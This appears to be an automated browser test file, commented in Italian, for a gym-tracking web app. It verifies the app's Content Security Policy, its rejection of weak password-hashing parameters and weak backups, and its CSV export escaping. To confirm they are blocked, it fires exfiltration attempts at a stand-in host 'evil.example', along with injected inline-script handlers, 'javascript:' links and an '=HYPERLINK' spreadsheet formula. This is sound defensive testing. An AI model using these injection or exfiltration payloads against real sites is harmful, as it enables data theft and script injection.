// Sicurezza (v58): lista dei posti ammessi (CSP), parametri della password dal server, backup con protezione debole, CSV
const APP='file://'+require('path').resolve(__dirname,'..')+'/Palestra.html';
const {chromium}=require('./pw');const fs=require('fs');const {semina}=require('./scheda_prova');
const SRV='https://gymboard-push.lrantucci52.workers.dev';
let pass=0,fail=0;const out=[];function ok(c,m){if(c){pass++;out.push('  ok   '+m);}else{fail++;out.push('  FAIL '+m);}}
(async()=>{const b=await chromium.launch();
 try{
  const ctx=await b.newContext({viewport:{width:390,height:844},acceptDownloads:true});
  await ctx.route('https://ntfy.sh/**',r=>r.fulfill({status:200,body:'{}'}));
  let sale={sale:'c2FsZXNhbGVzYWxlc2FsZQ==',giri:1},leggi=0;
  await ctx.route(SRV+'/sync/**',r=>{const op=r.request().url().split('/sync/')[1];
    if(op==='sale')return r.fulfill({status:200,contentType:'application/json',headers:{'access-control-allow-origin':'*'},body:JSON.stringify(sale)});
    leggi++;return r.fulfill({status:401,contentType:'application/json',headers:{'access-control-allow-origin':'*'},body:'{"error":"accesso"}'});});
  await ctx.route('https://evil.example/**',r=>r.fulfill({status:200,headers:{'access-control-allow-origin':'*'},body:'x'}));
  const pg=await ctx.newPage();const errs=[];pg.on('pageerror',e=>errs.push(e.message));
  await ctx.addInitScript(()=>{window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective+' '+e.blockedURI));});
  await semina(pg);await pg.goto(APP);await pg.waitForTimeout(600);
  const E=(f,a)=>pg.evaluate(f,a),W=t=>pg.waitForTimeout(t);

  // ── CSP: c'e', e l'app intera funziona senza nessuna violazione
  const csp=await E(()=>{const m=document.querySelector('meta[http-equiv="Content-Security-Policy"]');return m?m.content:'';});
  ok(/script-src 'self' 'sha256-[A-Za-z0-9+/=]+';/.test(csp)&&/object-src 'none'/.test(csp)&&/base-uri 'none'/.test(csp)&&/connect-src 'self' https:\/\/gymboard-push\.lrantucci52\.workers\.dev https:\/\/ntfy\.sh/.test(csp),'pagina: lista dei posti ammessi (CSP)');
  await E(()=>{go('home');go('scheda');go('storico');go('progressi');});await W(400);
  await E(()=>{document.querySelector('[data-ptab=volume]').click();});await W(300);
  await E(()=>{document.querySelector('[data-ptab="1rm"]').click();document.querySelector('[data-ptab=heatmap]').click();go('peso');});await W(300);
  await E(()=>{openSettings();setPnl('aspetto');});await W(200);
  // foto del profilo (immagine data:) e suono del recupero (audio data:/blob:)
  await E(()=>{closeMo();renderAvatar(document.createElement('div'),'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','x');
    const a=document.createElement('div');document.body.appendChild(a);renderAvatar(a,'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','x');});
  await E(()=>{const g=getScheda()[0];startSession(g.id);});await W(500);
  await E(()=>{try{_gymAudioInit&&_gymAudioInit();}catch(e){}try{new Audio(_buildBeepURL()).load();}catch(e){}});await W(300);
  await E(()=>{const i=document.querySelector('#pg-session input[data-dec]');if(i){i.value='60';i.dispatchEvent(new Event('input',{bubbles:true}));}});await W(200);
  await E(()=>{minimizeSession();go('home');});await W(300);
  ok(await E(()=>window.__csp.length===0),'nessuna violazione usando l\'app (schermate, grafici, foto, suono, allenamento)'+(await E(()=>window.__csp.length?': '+window.__csp.join(' | '):'')));
  // un codice estraneo non puo' mandare dati altrove ne' caricare script esterni
  const fuori=await E(async()=>{let f='aperto';try{await fetch('https://evil.example/x?d=1');}catch(e){f='bloccato';}
    const s=document.createElement('script');s.src='https://evil.example/x.js';document.head.appendChild(s);
    const im=new Image();im.src='https://evil.example/p.png';await new Promise(r=>setTimeout(r,300));
    return {f,v:window.__csp.slice()};});
  ok(fuori.f==='bloccato','fetch verso un sito estraneo: bloccata');
  ok(fuori.v.some(x=>/script-src.*evil/.test(x))&&fuori.v.some(x=>/img-src.*evil/.test(x)),'script e immagini da un sito estraneo: bloccati');
  await E(()=>{window.__csp=[];});
  // codice scritto dentro la pagina (v68): anche se un testo rovinato o preparato da altri ci arrivasse, non parte
  const dentro=await E(async()=>{window.__x=0;const d=document.createElement('div');document.body.appendChild(d);
    d.innerHTML='<img src="data:," onerror="window.__x++"><button onclick="window.__x++">a</button><svg onload="window.__x++"></svg><a href="javascript:window.__x++">b</a>';
    d.querySelector('button').click();d.querySelector('a').click();const s=document.createElement('script');s.textContent='window.__x++';document.body.appendChild(s);
    await new Promise(r=>setTimeout(r,300));d.remove();return {x:window.__x,n:window.__csp.length,qui:/Palestra\.html/.test(location.href)};});
  ok(dentro.x===0&&dentro.n>=4&&dentro.qui,'onclick, onerror, onload, javascript: e <script> scritti nella pagina: nessuno parte ('+dentro.x+', '+dentro.n+' fermati)');
  await E(()=>{window.__csp=[];});

  // ── Accesso: il telefono rifiuta parametri della password indeboliti dal server
  await E(()=>{closeMo();});
  let r=await E(()=>_syAccedi('prova','password-lunga'));
  ok(r&&r.err&&leggi===0,'accesso: server che chiede 1 giro = rifiutato prima di mandare la chiave ('+(r&&r.err)+')');
  sale={sale:'c2FsZXNhbGVzYWxlc2FsZQ==',giri:99999};r=await E(()=>_syAccedi('prova','password-lunga'));
  ok(r&&r.err&&leggi===0,'accesso: 99.999 giri = rifiutato');
  sale={sale:'c2FsZQ==',giri:600000};r=await E(()=>_syAccedi('prova','password-lunga'));
  ok(r&&r.err&&leggi===0,'accesso: sale troppo corto = rifiutato');
  sale={sale:'c2FsZXNhbGVzYWxlc2FsZQ==',giri:6000000};r=await E(()=>_syAccedi('prova','password-lunga'));
  ok(r&&r.err&&leggi===0,'accesso: 6 milioni di giri (telefono bloccato) = rifiutato');
  sale={sale:'c2FsZXNhbGVzYWxlc2FsZQ==',giri:600000};r=await E(()=>_syAccedi('prova','password-lunga'));
  ok(r&&r.err==='Nome utente o password sbagliati'&&leggi===1,'accesso: 600.000 giri = si prova davvero ('+(r&&r.err)+')');
  ok(await E(()=>!_syAttivo()),'nessun account attivato');

  // ── Backup cifrato con protezione debole: rifiutato senza chiedere la password, nulla cambia
  const prima=await E(()=>JSON.stringify(S.sessioni));
  await E(()=>{openSettings();_bkApriCifrato({gymboard:'backup-cifrato',v:1,kdf:{nome:'PBKDF2-SHA256',giri:1000,sale:'c2FsZXNhbGVzYWxlc2FsZQ=='},iv:'AAAAAAAAAAAAAAAA',dati:'AAAAAAAAAAAAAAAAAAAAAA=='});});await W(300);
  ok(await E(()=>!document.getElementById('mo-bkpw').classList.contains('open')&&/danneggiato/.test(document.getElementById('notif').textContent)),'backup con 1.000 giri: "danneggiato", nessuna password chiesta');
  await E(()=>{_bkApriCifrato({gymboard:'backup-cifrato',v:1,kdf:{nome:'PBKDF2-SHA256',giri:310000,sale:'c2FsZXNhbGVzYWxlc2FsZQ=='},iv:'AAAAAAAAAAAAAAAA',dati:'AAAAAAAAAAAAAAAAAAAAAA=='});});await W(300);
  ok(await E(()=>document.getElementById('mo-bkpw').classList.contains('open')),'backup con 310.000 giri (quelli di GymBoard): chiede la password come prima');
  ok(await E(p=>JSON.stringify(S.sessioni)===p,prima),'dati invariati');
  await E(()=>closeMo());await W(300);

  // ── CSV: un nome che comincia con "=" resta testo in Excel; numeri e date invariati
  await E(()=>{const s=S.sessioni[0]||null;
    S.sessioni.unshift({id:'csvx',schedaId:getScheda()[0].id,data:today(),durata:60,esercizi:[
      {esercizioId:'z1',nome:'=HYPERLINK("http://x","clic")',serie:[{peso:80,rep:8,completata:true}]},
      {esercizioId:'z2',nome:'-Panca',serie:[{peso:'-5',rep:8,completata:true}]},
      {esercizioId:'z3',nome:'@Rematore',serie:[{peso:62.5,rep:10,completata:false}]}]});save();});
  const [dl]=await Promise.all([pg.waitForEvent('download'),E(()=>exportCSV())]);
  const csv=fs.readFileSync(await dl.path(),'utf8');
  ok(csv.includes('"\'=HYPERLINK(""http://x"",""clic"")"')&&csv.includes('"\'-Panca"')&&csv.includes('"\'@Rematore"'),'CSV: = - @ all\'inizio di un nome = testo (apostrofo)');
  ok(csv.includes('"-5"')&&csv.includes('"80";"8"')&&csv.includes('"62,5";"10"')&&csv.charCodeAt(0)===0xFEFF&&csv.includes('\r\n')&&/"\d{4}-\d{2}-\d{2}"/.test(csv)&&!/"'\d/.test(csv),'CSV: numeri con la virgola e date invariati; punto e virgola, a capo e segno iniziale per Excel in italiano (v64)');
  ok(errs.length===0,'nessun errore'+(errs.length?': '+errs.join(' | '):''));
 }catch(e){fail++;out.push('  FAIL INTERROTTO '+e.message);}
 await b.close();
 console.log(out.join('\n'));console.log('RISULTATO: '+pass+' superati, '+fail+' falliti');process.exit(fail?1:0);
})();
